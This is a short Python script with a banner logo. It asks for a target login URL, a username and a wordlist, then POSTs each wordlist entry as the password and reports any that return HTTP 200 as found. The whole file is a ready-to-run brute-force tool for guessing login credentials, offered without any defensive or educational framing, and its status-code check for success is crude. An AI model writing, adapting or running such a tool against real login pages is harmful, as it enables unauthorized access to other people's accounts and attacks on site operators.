import sys
import requests
import os
import subprocess

logo = r"""
--------------------------
   ____ ___  ___  ________
  / __ `__ \/ _ \/_  /_  /
 / / / / / /  __/ / /_/ /_
/_/ /_/ /_/\___/ /___/___/

-------------------------
"""

os.system("cls")

print(logo)
print("")

while True:
    url = input("Target URL: ").strip()

    if url.startswith(("http://", "https://")):
        break

    print("[-] URL must start with http:// or https://")

wordlist_path = input("Wordlist Path : ").strip()
username = input("Username: ").strip()

try:
    with open(wordlist_path, 'r') as file:
        wordlist = [line.strip() for line in file]
except FileNotFoundError:
    print("[ERROR] Wordlist file not found!")
    sys.exit(1)

def tentative_login(url, username, password):
    data = {
        'username': username,
        'password': password
    }
    response = requests.post(url, data=data)
    return response.status_code == 200

found_passwords = []

os.system("cls")
print(logo)
print("")

print("Trying..")

for password in wordlist:
    if tentative_login(url, username, password):
        found_passwords.append(password)
        print(f"[FOUND] {password}")

if found_passwords:
    print("[PASSWORD SUCCESS]")
    for password in found_passwords:
        print(f" - {password}")
else:
    print("\n[NOTFOUND]")
